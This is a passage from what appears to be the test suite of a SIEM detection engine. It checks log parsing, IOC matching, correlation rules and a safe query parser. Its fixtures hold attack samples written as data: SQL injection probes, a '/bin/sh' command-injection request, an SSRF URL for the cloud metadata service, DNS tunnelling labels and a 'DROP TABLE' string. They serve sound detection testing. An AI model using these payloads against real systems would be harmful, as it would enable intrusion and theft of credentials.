    ['OCSF, from a host here', ocsf('10.20.0.7'), hit],
    ['OCSF, from a host here over IPv6', ocsf('fd12:3456::7'), hit],
    ['OCSF, marked outbound', ocsf('198.51.100.9', { direction_id: 2 }), hit],
    ['OCSF, marked inbound', ocsf('10.20.0.7', { direction_id: 1 }), inbound],
    ['CEF, from outside', cef('198.51.100.9'), inbound],
    ['CEF, from a host here', cef('10.20.0.7'), hit],
    ['CEF, marked outbound', cef('198.51.100.9', ' deviceDirection=1'), hit],
    ['CEF, marked inbound', cef('10.20.0.7', ' deviceDirection=0'), inbound],
  ])('looks at who sent it: %s', (_name, request, expected) => {
    expect(iocRuleHits(request, listed, 'domain')).toEqual(expected);
    expect(iocRuleHits(request, 'examplescan/1.0', 'user_agent')).toEqual(expected);
  });

  it('still opens a case for a CEF connection that is not a web request', () => {
    const flow = event(
      `CEF:0|Northwind|Firewall|1.0|100|Flow|3|rt=1798459200000 src=198.51.100.9 dhost=${listed} act=allow`
    );
    expect(iocRuleHits(flow, listed, 'domain')).toEqual(hit);
    expect(iocRuleHits(flow, '198.51.100.9')).toEqual(hit);
    expect(iocRuleHits(cef('198.51.100.9'), '198.51.100.9')).toEqual(inbound);
  });

  it.each(['reset', 'reset-both', 'Rejected'])('takes the CEF action %s for blocked', (act) => {
    const flow = event(
      `CEF:0|Northwind|Firewall|1.0|100|Flow|3|rt=1798459200000 src=203.0.113.66 act=${act}`
    );
    expect(flow.outcome).toBe('blocked');
    expect(iocRuleHits(flow, '203.0.113.66')).toEqual(inbound);
  });
});

describe('sshd lines from a listed address', () => {
  const read = (message: string) => {
    const res = parseSiemLine(`<38>Dec 28 12:00:00 app-1 sshd[812]: ${message}`);
    if (!res.ok) throw new Error(res.reason);
    expect(res.event.src_ip).toBe('203.0.113.66');
    return res.event;
  };

  it.each([
    'Received disconnect from 203.0.113.66 port 51234:11: Bye Bye [preauth]',
    'Disconnected from 203.0.113.66 port 51234 [preauth]',
    'error: maximum authentication attempts exceeded for root from 203.0.113.66 port 51234 ssh2 [preauth]',
    'Postponed publickey for root from 203.0.113.66 port 51234 ssh2 [preauth]',
    'Did not receive identification string from 203.0.113.66 port 51234',
    'User root from 203.0.113.66 not allowed because not listed in AllowUsers',
    'Failed publickey for root from 203.0.113.66 port 51234 ssh2',
    'Failed keyboard-interactive/pam for root from 203.0.113.66 port 51234 ssh2',
    'refused connect from 203.0.113.66 (203.0.113.66)',
  ])('opens nothing for a refused attempt: %s', (message) => {
    const event = read(message);
    expect(event.outcome).toBe('denied');
    // Only the failed password itself counts towards the brute force rules.
    expect(event.tags).not.toContain('auth_failure');
    expect(iocRuleHits(event, '203.0.113.66')).toEqual({ inbound: true, matches: 0 });
  });

  it.each([
    'Accepted publickey for deploy from 203.0.113.66 port 51234 ssh2',
    'Received disconnect from 203.0.113.66 port 51234:11: disconnected by user',
    'Connection from 203.0.113.66 port 51234 on 198.51.100.20 port 22',
  ])('still opens a case otherwise: %s', (message) => {
    expect(iocRuleHits(read(message), '203.0.113.66')).toEqual({ inbound: false, matches: 1 });
  });
});

describe('OCSF network records', () => {
  const flow = (extra: Record<string, unknown>) => {
    const res = parseSiemLine(
      JSON.stringify({
        class_uid: 4001,
        category_uid: 4,
        activity_id: 6,
        severity_id: 1,
        time: '2026-12-28T12:00:00Z',
        src_endpoint: { ip: '203.0.113.77', port: 40112 },
        dst_endpoint: { ip: '198.51.100.20', port: 22 },
        status_code: 'OK',
        ...extra,
      })
    );
    if (!res.ok) throw new Error(res.reason);
    return res.event;
  };

  it.each([
    ['denied', { action: 'Denied', action_id: 2, disposition: 'Blocked', disposition_id: 2 }],
    ['denied', { action_id: 2, status_id: 1 }],
    ['blocked', { disposition_id: 2 }],
    ['blocked', { disposition_id: 6, status_id: 1 }],
    ['blocked', { disposition_id: 21 }],
    ['blocked', { disposition_id: 25 }],
    ['success', { action_id: 1, disposition_id: 1, status_id: 1 }],
    ['unknown', { disposition_id: 19 }],
  ])('reads %s from %j', (outcome, extra) => {
    expect(flow(extra).outcome).toBe(outcome);
  });

  it('opens nothing for a listed address that the firewall refused', () => {
    const rules = BUILTIN_SIEM_RULES.map(compileSiemRule);
    const mark = (event: NormalizedSiemEvent) =>
      applySiemIocMatches(
        [event],
        matchSiemIocs(
          [event],
          [
            {
              ioc_type: 'cidr',
              ioc_value: '203.0.113.0/24',
              severity: 'high',
              confidence: 90,
              source: 'northwind-feed',
            },
          ]
        )
      );
    const refused = mark(flow({ action_id: 2, disposition_id: 2 }));
    expect(refused[0]).toMatchObject({ severity: 'info', tags: ['ocsf', 'ioc_hit_inbound'] });
    expect(evaluateSiemRules(refused, rules)).toEqual([]);
    const allowed = mark(flow({ action_id: 1, disposition_id: 1 }));
    expect(evaluateSiemRules(allowed, rules).map((match) => match.rule_key)).toEqual([
      'siem:egress_or_dns_ioc_hit',
    ]);
  });

  it('opens nothing for a listed address that only sent a web request', () => {
    const request = {
      class_uid: 4002,
      activity_id: 3,
      status_id: 1,
      http_request: {
        http_method: 'GET',
        url: { path: '/catalog' },
        user_agent: 'examplescan/1.0',
      },
      http_response: { code: 200 },
    };
    expect(iocRuleHits(flow(request), '203.0.113.77')).toEqual({ inbound: true, matches: 0 });
    // Not a client: the web server that a host here contacted.
    expect(iocRuleHits(flow(request), '198.51.100.20')).toEqual({ inbound: false, matches: 1 });
    expect(iocRuleHits(flow({ ...request, class_uid: 4001 }), '203.0.113.77')).toEqual({
      inbound: false,
      matches: 1,
    });
  });
});

describe('syslog timestamps', () => {
  const failed = 'sshd[812]: Failed password for root from 203.0.113.7 port 51234 ssh2';

  it('parses syslog lines with RFC 3339 timestamps', () => {
    const line = `2026-12-30T10:00:00.123456+00:00 app-1 ${failed}`;
    for (const [raw, options] of [
      [`<38>${line}`, {}],
      [line, {}],
      [line, { formatHint: 'syslog' as const }],
      [line.replace('10:00:00.123456+00:00', '12:00:00.123456+02:00'), {}],
    ] as const) {
      const res = parseSiemLine(raw, options);
      expect(res).toMatchObject({
        ok: true,
        event: {
          source_type: 'syslog',
          source_name: 'sshd',
          host: 'app-1',
          observed_at: '2026-12-30T10:00:00.123Z',
          src_ip: '203.0.113.7',
          actor: 'root',
          message: failed.slice('sshd[812]: '.length),
        },
      });
      if (res.ok) expect(res.event.tags).toContain('auth_failure');
    }
    expect(detectSiemFormat('2026-12-30T10:00:00Z 2001:db8::7 sudo: pam_unix(sudo:auth)')).toBe(
      'syslog'
    );
    expect(parseSiemLine(`<38>2026-13-30T10:00:00Z app-1 ${failed}`).ok).toBe(false);
  });

  it('does not take other lines that start with an RFC 3339 timestamp for syslog', () => {
    const at = '2026-12-30T10:00:00Z';
    for (const line of [
      `${at} INFO server: started`,
      `${at} warn worker[12]: slow`,
      `${at} ERROR: could not connect`,
      `${at} [main] server: started`,
      `${at} stdout F level=info msg: started`,
      `${at} app-1 started without a tag`,
      `${at} app-1`,
    ]) {
      expect(detectSiemFormat(line), line).toBe(null);
    }
    expect(
      detectSiemFormat(
        `${at} [INFO] 198.51.100.53:54321 - 12345 "A IN example.com. udp 80 false 512" NOERROR qr 61 0.0012s`
      )
    ).toBe('dns_query');
    expect(detectSiemFormat(`${at}|10.0.4.12|example.com|A|NOERROR`)).toBe('dns_query');
    expect(
      detectSiemFormat(`${at} fw-1 CEF:0|Northwind|WAF|1.0|101|Blocked|7|src=203.0.113.7`)
    ).toBe('cef');
  });

  it.each([
    ['late December, received in January', 'Dec 31 23:59:58', '2027-01-01T00:00:03Z', 2026],
    ['a host west of UTC', 'Dec 31 18:00:00', '2027-01-01T02:00:00Z', 2026],
    ['a host east of UTC', 'Jan  1 00:29:00', '2026-12-31T22:30:00Z', 2027],
    ['an ordinary line', 'Jun 15 08:00:00', '2026-06-15T08:00:01Z', 2026],
    ['a backlog from ten months ago', 'Feb 20 08:00:00', '2026-12-30T08:00:00Z', 2026],
    ['a leap day', 'Feb 29 08:00:00', '2029-01-05T08:00:00Z', 2028],
  ])('works out the year of a line without one: %s', (_name, stamp, receivedAt, year) => {
    const res = parseSiemLine(`<38>${stamp} app-1 ${failed}`, {
      defaultYear: new Date(receivedAt).getUTCFullYear(),
      receivedAt: new Date(receivedAt),
    });
    expect(res.ok && res.event.observed_at.slice(0, 4)).toBe(String(year));
    expect(res.ok && res.event.observed_at.slice(11, 19)).toBe(stamp.slice(7));
  });

  it('keeps a line whose date does not exist in any nearby year', () => {
    expect(
      parseSiemLine(`<38>Feb 29 08:00:00 app-1 ${failed}`, {
        receivedAt: new Date('2026-03-02T00:00:00Z'),
      })
    ).toMatchObject({ ok: true, event: { observed_at: '2026-03-01T08:00:00.000Z' } });
  });
});

describe('routine activity', () => {
  const audit = (action: string) => {
    const res = parseSiemLine(
      JSON.stringify({
        '@timestamp': 1798460000000,
        action,
        actor: 'northwind-ci',
        org: 'northwind',
        repo: 'northwind/api-service',
      })
    );
    if (!res.ok) throw new Error(res.reason);
    return res.event;
  };

  it.each([
    'workflows.created_workflow_run',
    'workflows.prepared_workflow_job',
    'workflows.completed_workflow_run',
    'workflows.approve_workflow_job',
    'workflows.reject_workflow_job',
    'workflows.cancel_workflow_run',
    'workflows.rerun_workflow_run',
    'workflows.enable_workflow',
    'workflows.pin_workflow',
    'workflows.unpin_workflow',
    'org.self_hosted_runner_online',
    'repo.self_hosted_runner_offline',
    'secret_scanning.enable',
    'secret_scanning_new_repos.enable',
    'org.secret_scanning_push_protection_enable',
    'org.secret_scanning_push_protection_new_repos_enable',
    'repository_secret_scanning_push_protection.enable',
    'business_secret_scanning_push_protection.enabled_for_new_repos',
    'repository_secret_scanning_push_protection_bypass_list.enable',
    'org_secret_scanning_push_protection_bypass_list.remove',
  ])('does not call %s tampering', (action) => {
    const event = audit(action);
    expect(event.severity).toBe('info');
    expect(event.mitre_techniques).toEqual([]);
    expect(event.tags.filter((tag) => /tamper|secret_access/.test(tag))).toEqual([]);
    expect(event.tags).toHaveLength(3);
  });

  it.each([
    ['workflows.disable_workflow', 'high', 'scm_workflow_tamper'],
    ['workflows.delete_workflow_run', 'high', 'scm_workflow_tamper'],
    ['workflows.bypass_protection_rules', 'high', 'scm_workflow_tamper'],
    ['org.set_default_workflow_permissions', 'high', 'scm_workflow_tamper'],
    ['repo.set_fork_pr_workflows_policy', 'high', 'scm_workflow_tamper'],
    ['org.register_self_hosted_runner', 'high', 'scm_workflow_tamper'],
    ['hook.create', 'high', 'scm_workflow_tamper'],
    ['repo.create_actions_secret', 'high', 'scm_secret_tamper'],
    ['repository_secret_scanning.disable', 'critical', 'scm_secret_tamper'],
    ['repository_secret_scanning_push_protection.disable', 'critical', 'scm_secret_tamper'],
    [
      'business_secret_scanning_push_protection.disabled_for_new_repos',
      'critical',
      'scm_secret_tamper',
    ],
    [
      'repository_secret_scanning_push_protection_bypass_list.disable',
      'critical',
      'scm_secret_tamper',
    ],
    ['repository_secret_scanning_push_protection_bypass_list.add', 'critical', 'scm_secret_tamper'],
    ['secret_scanning_push_protection.bypass', 'critical', 'scm_secret_tamper'],
    ['secret_scanning_push_protection_request.approve', 'critical', 'scm_secret_tamper'],
    ['secret_scanning_push_protection_request.complete', 'critical', 'scm_secret_tamper'],
    ['secret_scanning_push_protection_request.deny', 'high', 'scm_secret_tamper'],
    ['org.secret_scanning_push_protection_custom_message_updated', 'high', 'scm_secret_tamper'],
  ])('still raises %s', (action, severity, tag) => {
    const event = audit(action);
    expect(event.severity).toBe(severity);
    expect(event.tags).toContain(tag);
  });

  it('ignores IPv6 reverse lookups when scoring DNS tunneling', () => {
    for (const rcode of ['NOERROR', 'NXDOMAIN']) {
      const lines = Array.from({ length: 20 }, (_, i) => {
        const digits = createHash('sha256').update(`host-${i}`).digest('hex').slice(0, 32);
        const name = `${[...digits].join('.')}.ip6.arpa`;
        const at = `2026-12-28T12:20:${String(i).padStart(2, '0')}Z`;
        return `dns_query|${at}|198.51.100.55|${name}|PTR|${rcode}|192.0.2.53`;
      });
      const { events } = parseSiemBatch(lines);
      expect(events).toHaveLength(20);
      for (const event of events) {
        expect(event.severity).toBe('info');
        expect(event.tags).not.toContain('dns_tunneling_suspect');
        expect(event.tags).not.toContain('dga_suspect');
      }
      expect(evaluateSiemRules(events, BUILTIN_SIEM_RULES.map(compileSiemRule))).toEqual([]);
    }

    // Data can still be carried under the same suffix.
    const hex = createHash('sha256').update('northwind').digest('hex');
    for (const name of [
      `${hex.slice(0, 60)}.1.ip6.arpa`,
      `${[...hex.slice(0, 31)].join('.')}.${hex.slice(0, 32)}.ip6.arpa`,
      `${[...hex.slice(0, 40)].join('.')}.ip6.arpa`,
      `${[...hex.slice(0, 32)].join('.')}.ip6.arpa.evil.example`,
    ]) {
      expect(scoreDnsTunnelingAndDga(name).dns_tunneling_suspect, name).toBe(true);
    }
  });
});

describe('declarative Sigma-style SIEM correlation engine and built-in rules', () => {
  it('compiles every built-in rule cleanly with a unique rule key', () => {
    const uniqueKeys = new Set(BUILTIN_SIEM_RULES.map((r) => r.rule_key));
    expect(uniqueKeys.size).toBe(BUILTIN_SIEM_RULES.length);
    expect(() => BUILTIN_SIEM_RULES.map(compileSiemRule)).not.toThrow();
  });

  it('correlates WAF probe wave -> origin 5xx spike sequence and CloudTrail escalation -> StopLogging sequence', () => {
    const lines: string[] = [];
    // 3 SQLi probes followed by 3 origin 500s on api.northwind.example
    for (let i = 0; i < 3; i += 1) {
      lines.push(
        JSON.stringify({
          RayID: `probe-${i}`,
          EdgeStartTimestamp: `2026-12-28T12:00:0${i}Z`,
          ClientIP: '198.51.100.40',
          ClientRequestHost: 'api.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: `/api/v1/items?id=${i}%20union%20select%201`,
          EdgeResponseStatus: 403,
          Action: 'log',
          RuleID: 'waf-sqli-1',
        })
      );
    }
    for (let i = 0; i < 3; i += 1) {
      lines.push(
        JSON.stringify({
          RayID: `err-${i}`,
          EdgeStartTimestamp: `2026-12-28T12:01:0${i}Z`,
          ClientIP: '198.51.100.40',
          ClientRequestHost: 'api.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: `/api/v1/items?id=${i}`,
          EdgeResponseStatus: 500,
          Action: 'allow',
        })
      );
    }
    // CloudTrail IAM escalation -> StopLogging by same actor
    lines.push(
      JSON.stringify({
        eventTime: '2026-12-28T12:02:00Z',
        eventSource: 'iam.amazonaws.com',
        eventName: 'AttachUserPolicy',
        sourceIPAddress: '203.0.113.15',
        userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/ci-bot' },
      }),
      JSON.stringify({
        eventTime: '2026-12-28T12:05:00Z',
        eventSource: 'cloudtrail.amazonaws.com',
        eventName: 'StopLogging',
        sourceIPAddress: '203.0.113.15',
        userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/ci-bot' },
      })
    );

    const parsed = parseSiemBatch(lines);
    const compiled = BUILTIN_SIEM_RULES.map(compileSiemRule);
    const matches = evaluateSiemRules(parsed.events, compiled);
    const keys = matches.map((m) => m.rule_key);
    expect(keys).toContain('siem:waf_probe_to_origin_5xx');
    expect(keys).toContain('siem:cloudtrail_iam_escalation_and_trail_stop');
  });

  it('evaluates sliding-window threshold, distinct threshold, and CIDR rules', () => {
    const lines: string[] = [];
    // Distributed brute force: 10 failed logins from 5 distinct IPs
    for (let i = 0; i < 10; i += 1) {
      lines.push(
        JSON.stringify({
          time_iso8601: `2026-12-28T12:10:${String(i * 3).padStart(2, '0')}Z`,
          remote_addr: `198.51.100.${10 + (i % 5)}`,
          host: 'auth.northwind.example',
          request_method: 'POST',
          request_uri: '/api/v1/auth/login',
          status: 401,
          http_user_agent: 'python-requests/2.32',
        })
      );
    }
    // K8s bulk secret enumeration (5 distinct secrets)
    for (let i = 0; i < 5; i += 1) {
      lines.push(
        JSON.stringify({
          apiVersion: 'audit.k8s.io/v1',
          kind: 'Event',
          auditID: `sec-${i}`,
          requestReceivedTimestamp: `2026-12-28T12:12:0${i}Z`,
          verb: 'get',
          user: { username: 'system:serviceaccount:prod:web' },
          sourceIPs: ['192.0.2.50'],
          objectRef: { namespace: 'prod', resource: 'secrets', name: `secret-${i}` },
          responseStatus: { code: 200 },
        })
      );
    }
    const parsed = parseSiemBatch(lines);
    const customCidrRule = compileSiemRule({
      rule_key: 'custom:test_cidr_match',
      title: 'Test CIDR match',
      description: 'Matches RFC 5737 test subnet',
      severity: 'medium',
      definition: {
        mode: 'single',
        where: [
          { field: 'src_ip', cidr: ['192.0.2.0/24'] },
          { field: 'http_status', gte: 200 },
        ],
      },
    });
    const compiled = [...BUILTIN_SIEM_RULES.map(compileSiemRule), customCidrRule];
    const matches = evaluateSiemRules(parsed.events, compiled);
    expect(matches.some((m) => m.rule_key === 'siem:distributed_waf_idp_brute_force')).toBe(true);
    expect(matches.some((m) => m.rule_key === 'siem:k8s_bulk_secret_enumeration')).toBe(true);
    expect(matches.some((m) => m.rule_key === 'custom:test_cidr_match')).toBe(true);
  });

  it('fires all 6 new v2 zero-regex SIEM correlation rules accurately', () => {
    const compiled = BUILTIN_SIEM_RULES.map(compileSiemRule);
    const parsedLines: string[] = [];

    // 1. siem:dns_tunneling_high_entropy_burst (5 queries across 5 distinct high-entropy subdomains)
    const tunnelLabels = [
      '4a6f686e446f653a73656372657430313233343536373839',
      '5b7e797f557e764b84767483768541424344454647484950',
      '6c8f8a80668f875c95878594879652535455565758596061',
      '7d909b917790986da69896a598a763646566676869707172',
      '8ea1aca288a1a97eb7a9a7b6a9b874757677787980818283',
    ];
    for (let i = 0; i < tunnelLabels.length; i += 1) {
      parsedLines.push(
        JSON.stringify({
          query_timestamp: `2026-12-28T13:00:0${i}Z`,
          query_name: `${tunnelLabels[i]}.exfil.bad.example`,
          query_type: 'TXT',
          rcode: 'NOERROR',
          srcaddr: '198.51.100.201',
        })
      );
    }

    // 2. siem:dga_nxdomain_wave (5 distinct DGA NXDOMAIN domains from single src_ip)
    const dgaDomains = [
      'xkqzmptvwr92k7.example',
      'qz7xkm9pvw3b8n.example',
      'm8k3x9q2p7v4n1.example',
      'vqxzkjwmprtbfn.example',
      'b7r4z9k2w8x6q3.example',
    ];
    for (let i = 0; i < dgaDomains.length; i += 1) {
      parsedLines.push(
        JSON.stringify({
          query_timestamp: `2026-12-28T13:01:0${i}Z`,
          query_name: dgaDomains[i],
          query_type: 'A',
          rcode: 'NXDOMAIN',
          srcaddr: '198.51.100.202',
        })
      );
    }

    // 3. siem:scm_branch_protection_disabled_then_push
    parsedLines.push(
      JSON.stringify({
        '@timestamp': '2026-12-28T13:02:00Z',
        action: 'protected_branch.destroy',
        actor: 'dev-compromised',
        org: 'northwind',
        repo: 'northwind/payments-api',
        actor_ip: '198.51.100.203',
      }),
      JSON.stringify({
        '@timestamp': '2026-12-28T13:03:00Z',
        action: 'git.push',
        actor: 'dev-compromised',
        org: 'northwind',
        repo: 'northwind/payments-api',
        actor_ip: '198.51.100.203',
      })
    );

    // 4. siem:waf_bypass_followed_by_edr_shell (step 0: WAF audit/allow RCE)
    parsedLines.push(
      JSON.stringify({
        RayID: 'bypass-1',
        EdgeStartTimestamp: '2026-12-28T13:04:00Z',
        ClientIP: '198.51.100.204',
        ClientRequestHost: 'app-prod-07.northwind.example',
        ClientRequestMethod: 'POST',
        ClientRequestURI: '/api/v1/export?cmd=/bin/sh',
        EdgeResponseStatus: 200,
        Action: 'log',
      })
    );

    // 5. siem:imds_ssrf_followed_by_cloud_iam_abuse
    parsedLines.push(
      JSON.stringify({
        RayID: 'ssrf-imds-1',
        EdgeStartTimestamp: '2026-12-28T13:05:00Z',
        ClientIP: '198.51.100.205',
        ClientRequestHost: 'proxy.northwind.example',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/api/v1/fetch?url=http://169.254.169.254/latest/meta-data/',
        EdgeResponseStatus: 200,
        Action: 'allow',
      }),
      JSON.stringify({
        eventTime: '2026-12-28T13:06:00Z',
        eventSource: 'iam.amazonaws.com',
        eventName: 'AttachRolePolicy',
        sourceIPAddress: '198.51.100.205',
        userIdentity: {
          type: 'AssumedRole',
          arn: 'arn:aws:sts::111122223333:assumed-role/app/i-1',
        },
      })
    );

    const parsed = parseSiemBatch(parsedLines).events;

    // Synthetic normalized ebpf_edr shell event (step 1 of rule 4) + MCP burst & secret read (rule 6)
    const extraEvents: NormalizedSiemEvent[] = [
      {
        observed_at: '2026-12-28T13:04:10.000Z',
        source_type: 'ebpf_edr',
        source_name: 'panoptes_ebpf',
        category: 'edr',
        action: 'edr:web_or_db_spawns_shell',
        outcome: 'logged',
        severity: 'critical',
        host: 'app-prod-07.northwind.example',
        target: '/bin/sh',
        tags: ['edr_shell', 'web_spawns_shell'],
        indicators: [],
        mitre_techniques: ['T1059.004'],
        attrs: {},
        raw_digest: '1'.repeat(64),
      },
      ...Array.from({ length: 5 }, (_, i) => ({
        observed_at: `2026-12-28T13:10:0${i}.000Z`,
        source_type: 'app_activity' as const,
        source_name: 'panoptes_mcp',
        category: 'mcp',
        action: `mcp.tool_${i}`,
        outcome: 'success' as const,
        severity: 'info' as const,
        actor: 'agent-token-01',
        http_path: '/mcp',
        tags: ['mcp_tool'],
        indicators: [],
        mitre_techniques: [],
        attrs: {},
        raw_digest: `2${String(i).padStart(63, '0')}`,
      })),
      {
        observed_at: '2026-12-28T13:10:30.000Z',
        source_type: 'k8s_audit',
        source_name: 'k8s_apiserver',
        category: 'k8s_audit',
        action: 'get:secrets',
        outcome: 'success',
        severity: 'medium',
        actor: 'agent-token-01',
        target: 'prod/secrets/db-master',
        tags: ['k8s_secret_read'],
        indicators: [],
        mitre_techniques: ['T1552.007'],
        attrs: {},
        raw_digest: '3'.repeat(64),
      },
    ];

    const matches = evaluateSiemRules([...parsed, ...extraEvents], compiled);
    const keys = matches.map((m) => m.rule_key);
    expect(keys).toContain('siem:dns_tunneling_high_entropy_burst');
    expect(keys).toContain('siem:dga_nxdomain_wave');
    expect(keys).toContain('siem:scm_branch_protection_disabled_then_push');
    expect(keys).toContain('siem:waf_bypass_followed_by_edr_shell');
    expect(keys).toContain('siem:imds_ssrf_followed_by_cloud_iam_abuse');
    expect(keys).toContain('siem:mcp_tool_burst_and_secret_access');
  });
});

describe('safe linear-time structured SIEM query parser (parseSiemQuery)', () => {
  it('parses allowlisted fields, AND, NOT, -field:val, quoted phrases, prefix wildcards, CIDR, and evaluates events', () => {
    expect(SIEM_QUERY_ALLOWED_FIELDS).toHaveLength(20);

    const ast = parseSiemQuery(
      'severity:high AND source:waf_http -outcome:blocked NOT country:CA path:/api/v1/* ip:198.51.100.0/24 method:post status:500 "sql injection" orders'
    );
    expect(ast.errors).toEqual([]);
    expect(ast.truncated).toBe(false);
    expect(ast.clauses).toHaveLength(10);
    expect(ast.clauses[0]).toEqual({
      field: 'severity',
      operator: 'eq',
      value: 'high',
      negated: false,
      quoted: false,
    });
    expect(ast.clauses[2]).toEqual({
      field: 'outcome',
      operator: 'eq',
      value: 'blocked',
      negated: true,
      quoted: false,
    });
    expect(ast.clauses[3]).toEqual({
      field: 'country',
      operator: 'eq',
      value: 'CA',
      negated: true,
      quoted: false,
    });
    expect(ast.clauses[4]).toEqual({
      field: 'path',
      operator: 'prefix',
      value: '/api/v1/',
      negated: false,
      quoted: false,
    });
    expect(ast.clauses[5]).toEqual({
      field: 'ip',
      operator: 'eq',
      value: '198.51.100.0/24',
      negated: false,
      quoted: false,
    });
    expect(ast.clauses[8]).toEqual({
      field: 'text',
      operator: 'contains',
      value: 'sql injection',
      negated: false,
      quoted: true,
    });
    expect(ast.normalized).toContain('severity:high AND source:waf_http AND NOT outcome:blocked');
    expect(ast.normalized).toContain('path:/api/v1/*');
    expect(ast.normalized).toContain('"sql injection"');

    const matchingEvent: NormalizedSiemEvent = {
      observed_at: '2026-12-28T12:00:00.000Z',
      source_type: 'waf_http',
      source_name: 'cloudflare_waf',
      category: 'waf',
      action: 'waf_log',
      outcome: 'logged',
      severity: 'high',
      host: 'api.northwind.example',
      src_ip: '198.51.100.42',
      src_country: 'US',
      http_method: 'POST',
      http_path: '/api/v1/orders',
      http_status: 500,
      waf_action: 'log',
      waf_rule_id: 'waf-sqli-orders',
      message: 'Detected sql injection probe on orders endpoint',
      tags: ['sqli', 'attack'],
      indicators: ['198.51.100.42'],
      mitre_techniques: ['T1190'],
      attrs: {},
      raw_digest: '4'.repeat(64),
    };
    expect(matchesSiemQuery(matchingEvent, ast)).toBe(true);
    expect(matchesSiemQuery({ ...matchingEvent, outcome: 'blocked' }, ast)).toBe(false);
    expect(matchesSiemQuery({ ...matchingEvent, http_path: '/healthz' }, ast)).toBe(false);
    expect(matchesSiemQuery({ ...matchingEvent, src_ip: '203.0.113.9' }, ast)).toBe(false);
  });

  it('rejects disallowed fields, SQL injection attempts, mid-string wildcards, OR, and enforces 16-clause / 512-char bounds in linear time', () => {
    expect(parseSiemQuery('password:secret').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('__proto__:polluted').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('sql:"1=1; DROP TABLE siem_events"').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('severity:urgent').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('status:999').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('ip:not-an-ip').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('path:/api/*/orders').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('severity:high OR severity:critical').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('"unterminated quote').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('severity:high NOT').errors.length).toBeGreaterThan(0);

    // > 512 chars rejected fail-closed
    const tooLong = parseSiemQuery('a'.repeat(513));
    expect(tooLong.truncated).toBe(true);
    expect(tooLong.clauses).toEqual([]);
    expect(tooLong.errors[0]).toContain('512');

    // > 16 clauses capped cleanly
    const tooMany = Array.from({ length: 20 }, (_, i) => `tag:t${i}`).join(' ');
    const capped = parseSiemQuery(tooMany);
    expect(capped.truncated).toBe(true);
    expect(capped.clauses).toHaveLength(16);
    expect(capped.errors[0]).toContain('16');

    // Fuzz & linear-time check
    const t0 = performance.now();
    void fc.assert(
      fc.property(fc.string({ maxLength: 600 }), (q) => {
        const res = parseSiemQuery(q);
        expect(res.clauses.length).toBeLessThanOrEqual(16);
        expect(Array.isArray(res.errors)).toBe(true);
      }),
      { numRuns: 300, seed: 20261228 }
    );
    expect(performance.now() - t0).toBeLessThan(200);
  });
});

describe('fast deterministic IOC matcher', () => {
  it('matches ip, IPv4/IPv6 cidr, domain/subdomain, sha256, user_agent, and ja3 across SIEM and EDR', () => {
    const sha = 'd'.repeat(64);
    const ja3 = 'e'.repeat(32);
    const iocs: SiemIocEntry[] = [
      {
        ioc_type: 'ip',
        ioc_value: '2001:0db8::1',
        severity: 'high',
        confidence: 90,
        source: 'feed-a',
      },
      {
        ioc_type: 'cidr',
        ioc_value: '198.51.100.0/24',
        severity: 'critical',
        confidence: 95,
        source: 'feed-b',
      },
      {
        ioc_type: 'cidr',
        ioc_value: '2001:db8:cafe::/48',
        severity: 'high',
        confidence: 85,
        source: 'feed-b',
      },
      {
        ioc_type: 'domain',
        ioc_value: 'c2.bad.example',
        severity: 'critical',
        confidence: 98,
        source: 'feed-c',
      },
      {
        ioc_type: 'sha256',
        ioc_value: sha,
        severity: 'critical',
        confidence: 100,
        source: 'feed-d',
      },
      {
        ioc_type: 'user_agent',
        ioc_value: 'sqlmap/1.8',
        severity: 'high',
        confidence: 88,
        source: 'feed-e',
      },
      { ioc_type: 'ja3', ioc_value: ja3, severity: 'medium', confidence: 75, source: 'feed-f' },
      // Inactive and expired IOCs must NOT match
      {
        ioc_type: 'ip',
        ioc_value: '203.0.113.9',
        severity: 'critical',
        confidence: 99,
        source: 'inactive',
        active: false,
      },
      {
        ioc_type: 'ip',
        ioc_value: '203.0.113.10',
        severity: 'critical',
        confidence: 99,
        source: 'expired',
        expires_at: '2026-12-01T00:00:00Z',
      },
    ];

    const siemBatch = parseSiemBatch([
      JSON.stringify({
        RayID: 'ioc-1',
        EdgeStartTimestamp: '2026-12-28T12:00:00Z',
        ClientIP: '198.51.100.42',
        ClientRequestHost: 'sub.c2.bad.example',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/probe',
        ClientRequestUserAgent: 'sqlmap/1.8 (https://example.com)',
        EdgeResponseStatus: 403,
        Action: 'block',
        JA3Hash: ja3,
      }),
      JSON.stringify({
        RayID: 'ioc-2',
        EdgeStartTimestamp: '2026-12-28T12:00:01Z',
        ClientIP: '203.0.113.9',
        ClientRequestHost: 'clean.northwind.example',
        EdgeResponseStatus: 200,
      }),
    ]);

    const edrEv = makeEdr({
      event_kind: 'network_connect',
      dest_ip: '2001:db8:cafe::99',
      sha256: sha,
    });

    const index = compileIocIndex(iocs, new Date('2026-12-28T12:00:00Z'));
    const hits = matchSiemIocs([...siemBatch.events, edrEv], index);
    const matchedTypes = new Set(hits.map((h) => h.ioc.ioc_type));
    expect(matchedTypes.has('cidr')).toBe(true);
    expect(matchedTypes.has('domain')).toBe(true);
    expect(matchedTypes.has('user_agent')).toBe(true);
    expect(matchedTypes.has('ja3')).toBe(true);
    expect(matchedTypes.has('sha256')).toBe(true);
    expect(hits.some((h) => h.ioc.source === 'inactive' || h.ioc.source === 'expired')).toBe(false);
  });
});

describe('WAF mitigation live-effectiveness analyzer', () => {
  it('computes ready_for_enforcing, needs_tuning, insufficient_traffic, and ready_for_retirement_after_fix', () => {
    const deployedAt = '2026-12-26T00:00:00.000Z';
    const now = new Date('2026-12-28T00:00:00.000Z'); // 48h observation

    const makeWafEvents = (
      benignClean: number,
      attackBlocked: number,
      benignCollision: number
    ): NormalizedSiemEvent[] => {
